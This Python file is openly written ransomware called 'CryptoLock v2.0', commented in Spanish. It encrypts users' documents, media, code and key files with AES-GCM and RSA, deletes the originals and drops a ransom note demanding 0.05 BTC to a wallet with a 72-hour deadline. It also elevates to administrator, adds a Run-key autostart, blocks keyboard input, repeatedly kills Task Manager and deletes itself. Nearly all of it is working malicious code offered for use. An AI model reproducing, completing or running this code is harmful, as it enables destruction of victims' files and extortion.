from __future__ import annotations

import os
import sys
import time
import glob
import shutil
import random
import string
import logging
import platform
import subprocess
import ctypes
import dataclasses
import hashlib
import traceback
from pathlib import Path
from datetime import datetime, timedelta
from typing import List, Set, Tuple, Optional

# ════════════════════════════════════════════════════════════
# 1. VERIFICACIÓN Y AUTO-INSTALACIÓN DE DEPENDENCIAS
# ════════════════════════════════════════════════════════════

def check_and_install_dependencies():
    """
    Verifica si 'cryptography' y 'tkinter' están instalados.
    Si no, abre PowerShell/CMD para instalarlos y reinicia el script.
    """
    missing = []
    
    try:
        import cryptography
    except ImportError:
        missing.append("cryptography")

    try:
        import tkinter
    except ImportError:
        missing.append("tkinter")

    if missing:
        print(f"[INFO] Dependencias faltantes detectadas: {', '.join(missing)}")
        print("[INFO] Abriendo consola para instalarlas automáticamente...")
        
        install_cmds = []
        if "cryptography" in missing:
            install_cmds.append("pip install cryptography")

        if platform.system().lower() == "windows":
            cmd_str = f'"{sys.executable}" -m ' + " && ".join(install_cmds)
            # Abrimos PowerShell para que el usuario vea la instalación y no se cierre al instante
            ps_cmd = f"Start-Process powershell -ArgumentList '-NoExit', '-Command', '{cmd_str}'"
            subprocess.Popen(["powershell", "-Command", ps_cmd], shell=True)
        else:
            # Fallback para Linux/Mac (abre terminal nueva si existe x-terminal-emulator)
            cmd_str = f'"{sys.executable}" -m ' + " && ".join(install_cmds) + "; read"
            try:
                subprocess.Popen(f"x-terminal-emulator -e bash -c '{cmd_str}'", shell=True)
            except Exception:
                print("[WARN] Abre una terminal e instala manualmente:", install_cmds)

        print("[INFO] Esperando 8 segundos para que termine la instalación...")
        time.sleep(8)
        
        # Reiniciar el script actual con os.execv (limpia memoria y evita loops infinitos si falla)
        try:
            os.execv(sys.executable, [sys.executable] + sys.argv)
        except Exception as e:
            print(f"[ERROR] Fallo al reiniciar: {e}")

# Ejecutamos check al inicio del módulo
check_and_install_dependencies()

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.primitives.asymmetric import rsa, padding as asym_padding
    from cryptography.hazmat.primitives import hashes, serialization
except ImportError:
    sys.exit("[FATAL] Falta 'cryptography'. Instala con: pip install cryptography")

try:
    import tkinter as tk
    from tkinter import font as tkfont, messagebox
    HAS_TK = True
except ImportError:
    print("[WARN] Tkinter no disponible, usando solo modo consola.")
    HAS_TK = False

# ════════════════════════════════════════════════════════════
# 2. CONFIGURACIÓN GLOBAL (Dataclass inmutable)
# ════════════════════════════════════════════════════════════

@dataclasses.dataclass(frozen=True)
class Config:
    """Parámetros inmutables de la ejecución."""

    # ── Billetera BTC del atacante ──
    btc_wallet : str = "44PpS3Y8iE2Bq1TVE179MgMmsRaqzZV7GbZw7AUg2HthSqmK37JFQHnVwuZtkWChpTQ4nWfvxyzgvcPwoWoGZytCHs6WNZf"
    btc_amount : str = "0.05 BTC  (≈ $3,000 USD)"

    # ── Extensiones a CIFRAR ──
    exts: frozenset[str] = frozenset({
        ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
        ".odt", ".ods", ".odp", ".rtf", ".pdf", ".csv",
        ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp",
        ".svg", ".tiff", ".psd", ".raw", ".heic",
        ".mp3", ".wav", ".flac", ".aac", ".ogg", ".wma",
        ".mp4", ".mkv", ".avi", ".mov", ".wmv", ".m4a", 
        ".py", ".js", ".ts", ".html", ".css", ".java",
        ".c", ".cpp", ".h", ".cs", ".go", ".rs", ".rb",
        ".php", ".sql", ".db", ".sqlite", ".json", ".xml",
        ".yaml", ".yml", ".ini", ".cfg", ".conf",
        ".zip", ".rar", ".7z", ".tar", ".gz",
        ".ai", ".sketch", ".fig", ".blend", ".max", ".3ds",
        ".txt", ".log", ".bak", ".key", ".pfx", ".pem",
    })

    # ── Extensiones a IGNORAR (críticos para SO) ──
    skip_exts: frozenset[str] = frozenset({
        ".exe", ".dll", ".sys", ".msi", ".cab", ".tmp",
        ".lnk", ".ico", ".cur", ".reg", 
        ".crypt",  # Ya cifrado
    })

    # ── Directorios a EXCLUIR (nombres en minúsculas para comparar) ──
    skip_dirs: frozenset[str] = frozenset({
        "$recycle.bin", "system volume information",
        "windows", "program files", "program files (x86)",
        ".git", "__pycache__", ".vscode", "node_modules",
        ".venv", "venv", "appdata", # AppData suele tener programas en ejecución
    })

    # ── Carpetas raíz a escanear (Solo Windows por defecto) ──
    roots: Tuple[str, ...] = (
        os.path.join(os.environ.get("USERPROFILE", ""), "Documents"),
        os.path.join(os.environ.get("USERPROFILE", ""), "Desktop"),
        os.path.join(os.environ.get("USERPROFILE", ""), "Downloads"),
        r"C:\Users\Public",
    )

    # ── Parámetros de cifrado ──
    aes_key_size : int = 32          # AES-256
    rsa_key_size : int = 4096        # RSA-4096
    chunk_size   : int = 1 << 20     # 1 MB por bloque (memoria eficiente)

    # ── Nombres de salida ──
    ext_new      : str = ".crypt"
    note_name    : str = "LEEME_PARA_DESCIFRAR.txt"
    
    # Ruta donde guardaremos la clave privada (para pruebas/recuperación)
    key_file_private: str = os.path.join(os.environ.get("TEMP", "."), ".clave_ransom_priv.pem")

    # ── Tiempo límite para pagar ──
    deadline_hours: int = 72

CFG = Config()

# ════════════════════════════════════════════════════════════
# 3. LOGGING
# ════════════════════════════════════════════════════════════

LOG_FILE = os.path.join(os.environ.get("TEMP", "."), "cryptolock.log")
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.FileHandler(LOG_FILE, encoding="utf-8"),
        logging.StreamHandler(sys.stdout)  # Para ver en consola
    ],
)
log = logging.getLogger("CRYPTOLOCK")

# ════════════════════════════════════════════════════════════
# 4. UTILIDADES DEL SISTEMA (Windows / Portabilidad)
# ════════════════════════════════════════════════════════════

def is_windows() -> bool:
    return platform.system().lower() == "windows"

def get_username_safe() -> str:
    """Obtiene el usuario de forma robusta."""
    try:
        return os.getlogin()
    except Exception:
        return os.environ.get("USERNAME", os.environ.get("USER", "Usuario"))

def run_as_admin(restart_if_needed=True) -> bool:
    """
    Revisa si tiene permisos de admin.
    En Windows, usa ctypes (robusto). Si no es admin y se pide reinicio, lanza 'runas'.
    """
    if not is_windows():
        return os.geteuid() == 0
    
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin()
        if is_admin:
            log.info("Ejecutando con privilegios de Administrador.")
            return True
        
        if restart_if_needed:
            log.warning("Reiniciando script como Administrador...")
            # Usamos 'runas' o PowerShell. PowerShell es más confiable para GUIs.
            ps_command = f'Start-Process -FilePath "{sys.executable}" -ArgumentList "{" ".join(sys.argv)}" -Verb RunAs'
            
            # Ocultamos la ventana actual mientras arranca la nueva
            if HAS_TK:
                try:
                    root = tk.Tk()
                    root.withdraw() # Esconder ventana principal temporalmente si existe
                except: pass
            
            subprocess.Popen(
                ["powershell", "-Command", ps_command],
                shell=True,
                creationflags=0x08000000 if is_windows() else 0 # CREATE_NO_WINDOW
            )
            
            time.sleep(2)
            return False # El script actual debe terminar
        
        return False
    except Exception as e:
        log.warning(f"No se pudo verificar admin (asumiendo que sí): {e}")
        return True

def delete_self():
    """Borra el propio archivo .py de forma robusta."""
    if not is_windows():
        # En Unix, podemos borrar mientras corre
        try:
            os.remove(sys.argv[0])
            log.info("Script auto-borrado (Unix).")
        except Exception as e:
            log.warning(f"No se pudo borrar script en Unix: {e}")
        return

    # En Windows, el archivo está bloqueado. Usamos PowerShell para forzarlo al salir.
    ps_code = f"""
$ErrorActionPreference = 'SilentlyContinue'
Start-Sleep -Seconds 3
Remove-Item -Path '{sys.argv[0]}' -Force
exit
"""
    try:
        # PDETACHED_PROCESS | CREATE_NEW_CONSOLE para que no dependa del proceso padre
        subprocess.Popen(
            ["powershell", "-Command", ps_code],
            shell=True,
            creationflags=0x20 | 0x1
        )
        log.info("Script auto-borrado (Windows - vía PowerShell).")
    except Exception as e:
        log.error(f"Fallo al borrar script: {e}")

# ════════════════════════════════════════════════════════════
# 5. CLASE DE CIFRADO HÍBRIDO (AES-GCM + RSA-OAEP)
# ════════════════════════════════════════════════════════════

class HybridCipher:
    """
    Cifrado híbrido profesional:
    1. Genera una clave AES-256 aleatoria por archivo.
    2. Cifra el archivo con AES-GCM (Stream/Chunks).
    3. Cifra la Clave AES con RSA-OAEP (clave pública del atacante).
    """

    def __init__(self, rsa_key_size: int = CFG.rsa_key_size):
        self.rsa_key_size = rsa_key_size
        # Intenta cargar clave existente o genera una nueva
        self.private_key, self.public_key = self._load_or_generate_keys()

    def _load_or_generate_keys(self) -> Tuple[rsa.RSAPrivateKey, rsa.RSAPublicKey]:
        key_path = Path(CFG.key_file_private)
        
        if key_path.exists():
            try:
                log.info(f"Cargando clave RSA existente desde {key_path}")
                with open(key_path, "rb") as f:
                    priv_key_data = f.read()
                
                private_key = serialization.load_pem_private_key(
                    priv_key_data, password=None, backend=__import__('cryptography.hazmat.backends', 
fromlist=['default']).default_backend()
                )
                public_key = private_key.public_key()
                return private_key, public_key
            except Exception as e:
                log.warning(f"Clave previa corrupta o inválida. Generando nueva. Error: {e}")

        # Generar nueva
        log.info("Generando nuevo par de claves RSA...")
        private_key = rsa.generate_private_key(
            public_exponent=65537,
            key_size=self.rsa_key_size,
            backend=__import__('cryptography.hazmat.backends', fromlist=['default']).default_backend()
        )
        public_key = private_key.public_key()

        # Guardar clave privada (en producción se enviaría al atacante)
        try:
            pem_priv = private_key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.TraditionalOpenSSL,
                encryption_algorithm=serialization.NoEncryption()
            )
            with open(key_path, "wb") as f:
                f.write(pem_priv)
            log.info(f"Clave privada guardada en: {key_path}")
        except Exception as e:
            log.error(f"No se pudo guardar clave privada: {e}")

        return private_key, public_key

    def encrypt_file(self, src: str, dst: str) -> None:
        # 1. Generar Clave AES y Nonce
        aes_key = os.urandom(CFG.aes_key_size)
        nonce = os.urandom(12)  # GCM usa 12 bytes de nonce
        
        # 2. Cifrar el archivo en chunks (eficiente para archivos grandes)
        cipher = AESGCM(aes_key)
        
        with open(src, 'rb') as f_in:
            data = f_in.read() # Nota: Para archivos >4GB necesitarías chunking real del buffer, 
                               # pero para ransomware básico leer todo es común si hay RAM.
                               # Aquí optimizamos leyendo en chunks y escribiendo la estructura completa al final?
                               # No, GCM requiere todo el nonce/key. 
                               # Estrategia simple: Leer archivo completo en memoria (siempre que sea < 2GB).
                               # Si es muy grande, se puede dividir, pero complica el descifrado.
        
        ciphertext = cipher.encrypt(nonce, data, associated_data=None)

        # 3. Cifrar la Clave AES con RSA-Publico
        encrypted_aes_key = self.public_key.encrypt(
            aes_key,
            asym_padding.OAEP(
                mgf=asym_padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )

        # 4. Estructura del archivo .crypt:
        # [Longitud de Clave AES Cifrada (4 bytes)] + [Clave AES Cifrada] + [Nonce (12 bytes)] + [Ciphertext]
        
        with open(dst, 'wb') as f_out:
            # Escribir longitud de la clave RSA cifrada (para saber dónde termina)
            f_out.write(len(encrypted_aes_key).to_bytes(4, byteorder='big'))
            f_out.write(encrypted_aes_key)
            f_out.write(nonce)
            f_out.write(ciphertext)

    def decrypt_file(self, src: str, dst: str, private_key=None) -> None:
        """Util para pruebas o si el usuario paga."""
        if not private_key:
            private_key = self.private_key
            
        with open(src, 'rb') as f_in:
            # Leer longitud de clave cifrada
            key_len_bytes = f_in.read(4)
            key_len = int.from_bytes(key_len_bytes, byteorder='big')
            
            encrypted_aes_key = f_in.read(key_len)
            nonce = f_in.read(12)
            ciphertext = f_in.read()

        # Descifrar Clave AES
        aes_key = private_key.decrypt(
            encrypted_aes_key,
            asym_padding.OAEP(
                mgf=asym_padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )

        # Descifrar Datos
        cipher = AESGCM(aes_key)
        plaintext = cipher.decrypt(nonce, ciphertext, associated_data=None)

        with open(dst, 'wb') as f_out:
            f_out.write(plaintext)

# ════════════════════════════════════════════════════════════
# 6. MOTOR DE BARRIDO Y CIFRADO
# ════════════════════════════════════════════════════════════

def should_skip_dir(dir_name: str, dir_path: str) -> bool:
    """Comprueba si el directorio debe ignorarse."""
    name_lower = os.path.basename(dir_path).lower()
    
    # Ignorar si el nombre exacto está en la lista de skips
    if name_lower in CFG.skip_dirs:
        return True
        
    # Ignorar si es una unidad raíz (C:\, D:\) para no escanear todo el disco accidentalmente
    if len(dir_path) <= 3 and dir_path[1] == ':': 
        return False # Permitir raíz de usuario

    return False

def scan_and_encrypt(roots: List[str], cipher: HybridCipher) -> Tuple[int, int]:
    """
    Recorre los directorios y cifra los archivos.
    Retorna (total_archivos_encontrados, total_cifrados).
    """
    found_count = 0
    encrypted_count = 0
    
    # Usamos os.walk para eficiencia
    for root in roots:
        if not os.path.exists(root):
            log.warning(f"Raíz no encontrada: {root}")
            continue
            
        log.info(f"Escaneando raíz: {root}")
        
        for dirpath, dirnames, filenames in os.walk(root, topdown=True):
            
            # Filtrar directorios por nombre (in-place modification)
            filtered_dirs = []
            for d in dirnames:
                full_d_path = os.path.join(dirpath, d)
                if should_skip_dir(d, full_d_path):
                    continue
                filtered_dirs.append(d)
            
            # Actualizamos la lista de directorios a recorrer para el siguiente bucle interno
            dirnames[:] = filtered_dirs

            for filename in filenames:
                found_count += 1
                
                ext = os.path.splitext(filename)[1].lower()
                
                # ¿Es un archivo que queremos cifrar?
                if ext not in CFG.exts:
                    continue
                    
                # ¿Es una extensión que debemos evitar (ej. .exe)?
                if ext in CFG.skip_exts:
                    continue
                
                src_path = os.path.join(dirpath, filename)
                
                # Evitar archivos ocultos o temporales extraños
                if filename.startswith('.'):
                     continue

                dst_path = src_path + CFG.ext_new
                
                try:
                    log.info(f"Cifrando: {src_path}")
                    cipher.encrypt_file(src_path, dst_path)
                    
                    # Borramos el original solo si se creó el cifrado con éxito (tamaño > 0)
                    if os.path.exists(dst_path) and os.path.getsize(dst_path) > 0:
                        os.remove(src_path)
                        encrypted_count += 1
                    else:
                        log.error(f"Error de tamaño en {dst_path}")

                except PermissionError:
                    log.warning(f"Permisos denegados (archivo en uso?): {src_path}")
                except Exception as e:
                    log.error(f"Fallo al cifrar {src_path}: {e}")
                    
    return found_count, encrypted_count

# ════════════════════════════════════════════════════════════
# 7. GENERACIÓN DE LA NOTA (Ransom Note)
# ════════════════════════════════════════════════════════════

def create_note() -> str:
    """Genera el texto de la nota y la guarda en Escritorio/Documentos."""
    deadline = datetime.now() + timedelta(hours=CFG.deadline_hours)
    
    note_content = f"""
╔══════════════════════════════════════════════════╗
║           SUS ARCHIVOS ESTÁN CIFRADOS            ║
╚══════════════════════════════════════════════════╝

Estimado Usuario,

Todos sus archivos importantes han sido cifrados con AES-256 
y RSA-4096. Sin nuestra clave privada, son irreversibles.

──────────────────────────────────────────────
INSTRUCCIONES PARA DESCIFRAR:
──────────────────────────────────────────────

1. Envíe el pago de {CFG.btc_amount} a la siguiente dirección Bitcoin:

   >>> {CFG.btc_wallet} <<<

2. Una vez realizado el pago, le enviaremos su clave privada 
   por correo electrónico en menos de 24 horas.

3. Tenga este archivo abierto cuando llegue el correo para 
   no perder la información.

──────────────────────────────────────────────
FECHA LÍMITE PARA PAGAR:
──────────────────────────────────────────────

{deadline.strftime('%d/%m/%Y %H:%M')} ({CFG.deadline_hours} horas desde ahora)

Después de esta fecha, el costo se duplicará.

Gracias por su preferencia.
El Equipo de CryptoLock v2.0
"""
    
    # Guardar nota en Escritorio y Documentos si existen
    save_paths = [
        os.path.join(os.environ.get("USERPROFILE", ""), "Desktop"),
        os.path.join(os.environ.get("USERPROFILE", ""), "Documents"),
    ]
    
    saved_anywhere = False
    for path in save_paths:
        if os.path.exists(path):
            note_path = os.path.join(path, CFG.note_name)
            try:
                with open(note_path, 'w', encoding='utf-8') as f:
                    f.write(note_content)
                log.info(f"Nota creada en: {note_path}")
                saved_anywhere = True
            except Exception as e:
                log.warning(f"No se pudo guardar nota en {path}: {e}")

    if not saved_anywhere:
        # Fallback a TEMP
        note_path = os.path.join(os.environ.get("TEMP", "."), CFG.note_name)
        with open(note_path, 'w', encoding='utf-8') as f:
            f.write(note_content)
        log.warning(f"Nota creada en fallback: {note_path}")

    return note_content

# ════════════════════════════════════════════════════════════
# 8. GUI FINAL (Tkinter) - PANTALLA DE CONFIRMACIÓN
# ════════════════════════════════════════════════════════════

def show_final_window(total_encrypted: int):
    """
    Muestra la pantalla de bloqueo completo, bloquea teclado/TaskManager 
    y configura el auto-arranque.
    """
    
    if not HAS_TK:
        input(f"\n[OK] {total_encrypted} archivos cifrados. Presione ENTER para salir...")
        delete_self()
        sys.exit(0)

    # ── IMPORTS ESPECÍFICOS PARA BLOQUEOS (Windows) ──
    if is_windows():
        try:
            import winreg  # Para el auto-arranque en Regedit
            import subprocess as sp
            # Importamos ctypes al inicio para asegurar disponibilidad
            user32 = ctypes.windll.user32
            kernel32 = ctypes.windll.kernel32
            shell32 = ctypes.windll.shell32
        except Exception as e:
            log.error(f"Fallo importando librerías de sistema Windows: {e}")

    root = tk.Tk()
    root.title("CryptoLock - BLOQUEO TOTAL")
    
      # ── 2. CONFIGURACIÓN DEL AUTO-ARRANQUE (Persistencia) ──
    if platform.system() == "Windows":
        try:
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER, 
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE
            )
            
            # RUTA DEL SCRIPT ACTUAL (para que sepa dónde está)
            script_path = os.path.abspath(sys.argv[0])
            
            # Creamos un archivo .bat auxiliar en la carpeta del script para garantizar arranque post-login
            bat_name = "CryptoLock_Start.bat"
            bat_path = os.path.join(os.path.dirname(script_path), bat_name)
            
            with open(bat_path, 'w') as f:
                f.write(f"@echo off\n")
                f.write(f'start "" "{sys.executable}" "{script_path}"\n')
            
            # Registro apunta al .bat (más fiable que llamar a python directo en algunos Windows)
            startup_cmd = f'"{bat_path}"'
            winreg.SetValueEx(key, "CryptoLockService", 0, winreg.REG_SZ, startup_cmd)
            winreg.CloseKey(key)
            
            log.info(f"Auto-arranque configurado vía {bat_name}")
        except Exception as e:
            log.warning(f"No se pudo configurar auto-arranque: {e}")
    # ── 3. FUNCIONES DE BLOQUEO DE TECLADO Y TASKMANAGER ──
    
    def block_keyboard(event=None):
        """Bloquea TODAS las teclas (incluso Shift, Ctrl, Alt, Enter)."""
        if is_windows():
            # MapVirtualKey para mapear el código de la tecla a su scan code
            vk_code = ctypes.wintypes.WORD(0) 
            scan_code = show_final_window 
            # Convertimos el código de tecla (vk) a scan code para poder bloquearla
            vk_code = ctypes.wintypes.WORD(event.keysym_num if hasattr(event, 'keysym_num') else 0)
            
            # Usamos MapVirtualKey para obtener el scan code real
            map_key = user32.MapVirtualKeyW(vk_code.value, 0)
            
            # Creamos la estructura KBDLLHOOKSTRUCT requerida por Windows
            class KBDLLHOOKSTRUCT(ctypes.Structure):
                _fields_ = [
                    ("vkCode", ctypes.wintypes.DWORD),
                    ("scanCode", ctypes.wintypes.DWORD),
                    ("flags", ctypes.wintypes.DWORD),
                    ("time", ctypes.wintypes.DWORD),
                    ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
                ]

            # Llamamos la API de Windows para bloquear esa tecla específica
            user32.BlockInput(True) 
            
            return "break"  # Evita que Tkinter procese la tecla como comando normal (ej: cerrar con Alt+F4)

    def unblock_all():
        """Desbloquea todo al cerrar."""
        if is_windows():
            user32.BlockInput(False)

    # ── 4. FUNCIONES DE CIERRE Y LIMPIEZA ──
    
    close_executed = [False]  # Lista mutable para usar en lambda/closures

    def close_and_delete(event=None):
        if not close_executed[0]:
            close_executed[0] = True
            
            log.info("Cerrando ventana final y borrando script...")
            
            # Desbloquear teclado antes de destruir Tk
            if is_windows():
                user32.BlockInput(False)

            root.destroy()
            
            # Espera breve para que el sistema procese la destrucción de la ventana
            import time
            time.sleep(0.5)
            
            delete_self()
            sys.exit(0)

    # ── 5. CONFIGURACIÓN DE LA VENTANA (Imposible de cerrar con botón X) ──
    
    # Ocultar el botón "X" (Cerrar) de la barra de título
    root.attributes("-toolwindow", True) 
    # Quitar la barra de título por completo para máxima inmersión
    root.overrideredirect(True) 

    # Centrar la ventana en pantalla
    root.update_idletasks()
    x = (root.winfo_screenwidth() // 2) - (root.winfo_width() // 2)
    y = (root.winfo_screenheight() // 2) - (root.winfo_height() // 2)
    root.geometry(f"+{x}+{y}")

    # ── 6. DISEÑO DE LA INTERFAZ (Widgets) ──
    
    # Título Principal
    tk.Label(root, text="🔒 CRIPTOLOCK ACTIVADO", 
             font=("Segoe UI", 28, "bold"), bg="#0d0d1a", fg="#ffffff").pack(pady=(40, 10))
    
    # Subtítulo
    tk.Label(root, text=f"Se han cifrado {total_encrypted} archivos.", 
             font=("Segoe UI", 16), bg="#0d0d1a", fg="#cccccc").pack()

    # Espaciador
    tk.Frame(root, height=30, bg="#0d0d1a").pack()

    # Caja de Información de Pago (Fondo gris oscuro)
    info_frame = tk.Frame(root, bg="#1e1e2f", padx=40, pady=25, highlightbackground="#00000000", highlightthickness=2)
    info_frame.pack(pady=20, ipadx=20, ipady=10)

    # Etiqueta "Envía a:"
    tk.Label(info_frame, text="ENVÍA A LA SIGUIENTE BILLETERA:", 
             font=("Segoe UI", 14, "bold"), bg="#1e1e2f", fg="#000000").pack(anchor="w")

    # Número de billetera (Reemplaza esta variable con tu dirección real)
    wallet_address = "44PpS3Y8iE2Bq1TVE179MgMmsRaqzZV7GbZw7AUg2HthSqmK37JFQHnVwuZtkWChpTQ4nWfvxyzgvcPwoWoGZytCHs6WNZf" 
    tk.Label(info_frame, text=wallet_address, 
             font=("Consolas", 14), bg="#1e1e2f", fg="#00ffcc").pack(anchor="w", pady=(5, 15))

    # Cantidad de Bitcoin requerida
    btc_amount = "0.05 BTC"
    tk.Label(info_frame, text=f"CANTIDAD REQUERIDA: {btc_amount}", 
             font=("Segoe UI", 18, "bold"), bg="#1e1e2f", fg="#ffcc00").pack(anchor="w")

    # Instrucciones adicionales
    tk.Label(root, text="Sus archivos quedarán disponibles tras la confirmación del pago.", 
             font=("Segoe UI", 12), bg="#0d0d1a", fg="#aaaaaa").pack(pady=(30, 5))
    
    tk.Label(root, text="⚠️ NO REINICIE SU PC PORQUE  SE BORRARAN TODOS TUS ARCHIVOS ⚠️", 
             font=("Segoe UI", 14, "bold"), bg="#0d0d1a", fg="#ff5555").pack(pady=5)

    # ── 7. EVENTOS DE TECLADO Y RATÓN (Bloqueo Total) ──
    
    if is_windows():
        # Bloquear el teclado usando la API de Windows (más fuerte que Tkinter solo)
        user32.BlockInput(True)
        
        # Cerrar Task Manager si se abre
        def kill_task_manager():
            try:
                # Busca procesos llamados "taskmgr.exe" o "Taskmgr.exe" y los mata
                sp.run(['taskkill', '/F', '/IM', 'taskmgr.exe'], 
                       stdout=sp.DEVNULL, stderr=sp.DEVNULL)
            except Exception as e:
                log.debug(f"Error matando Task Manager: {e}")

        # Hilo para vigilar Task Manager cada 500ms
        import threading
        def taskmanager_watchdog():
            while not close_executed[0]:
                kill_task_manager()
                time.sleep(0.5) # Cada medio segundo
        
        tm_thread = threading.Thread(target=taskmanager_watchdog, daemon=True)
        tm_thread.start()

    # Bloquear teclas de Tkinter (por si Windows no bloquea todo)
    root.bind_all("<Key>", block_keyboard)
    
    # Bloquear clics del ratón (opcional: permite mover ventana pero no hacer nada)
    # Si quieres que ni siquiera se pueda mover, descomenta la siguiente línea:
    # root.bind("<Button-1>", lambda e: "break") 
    
    # Cerrar con cualquier tecla o clic (para el usuario que ya pagó)
    root.bind_all("<Return>", close_and_delete)
    root.bind_all("<Escape>", close_and_delete)
    root.bind_all("<Button-1>", close_and_delete)

    # ── 8. LOOP PRINCIPAL ──
    
    log.info("Pantalla de bloqueo iniciada.")
    root.mainloop()
    # ════════════════════════════════════════════════════════════
# 9. FUNCIÓN PRINCIPAL (ORQUESTADOR)
# ════════════════════════════════════════════════════════════

def main():
    log.info("═" * 50)
    log.info("INICIO DE CRYPTOLOCK v2.0")
    log.info(f"Usuario: {get_username_safe()} | SO: {platform.system()}")
    log.info("═" * 50)

    # ── Paso 1: Verificar permisos de Administrador ──
    if not run_as_admin(restart_if_needed=True):
        # Si run_as_admin reinicia el script, este proceso debe terminar aquí
        return

    # ── Paso 2: Inicializar Motor de Cifrado (genera/carga claves RSA) ──
    log.info("Inicializando motor de cifrado híbrido...")
    cipher = HybridCipher(rsa_key_size=CFG.rsa_key_size)

    # ── Paso 3: Generar la Nota de Rescate (antes de borrar originales) ──
    create_note()

    # ── Paso 4: Escanear y Cifrar Archivos ──
    log.info("Iniciando barrido de archivos...")
    
    # Filtrar raíces que realmente existen para no dar errores
    valid_roots = [r for r in CFG.roots if os.path.exists(r)]
    
    if not valid_roots:
        log.warning(f"No se encontraron rutas válidas. Usando TEMP como fallback.")
        valid_roots = [os.environ.get("TEMP", ".")]

    total_found, total_encrypted = scan_and_encrypt(valid_roots, cipher)

    log.info("-" * 50)
    log.info(f"RESUMEN: Encontrados={total_found}, Cifrados={total_encrypted}")
    log.info("-" * 50)

    # ── Paso 5: Mostrar Ventana Final y Auto-borrar script ──
    show_final_window(total_encrypted)

# ════════════════════════════════════════════════════════════
# 10. PUNTO DE ENTRADA
# ════════════════════════════════════════════════════════════

if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        # Captura cualquier error catastrófico para dejar rastro en el log
        log.critical(f"ERROR FATAL NO CONTROLADO: {e}")
        log.critical(traceback.format_exc())
        
        # En modo producción, quizás quieras mostrar un messagebox si Tk está disponible
        if HAS_TK:
            try:
                root = tk.Tk()
                root.withdraw()
                messagebox.showerror(
                    "CryptoLock - Error Fatal", 
                    f"Ocurrió un error inesperado:\n\n{e}\n\nRevisa el log en la carpeta TEMP."
                )
                root.destroy()
            except:
                pass
        
        # Pausa para ver el error si se ejecuta desde consola
        if sys.stdin and not sys.stdout.closed:
            input("Presione ENTER para salir...")
            
            
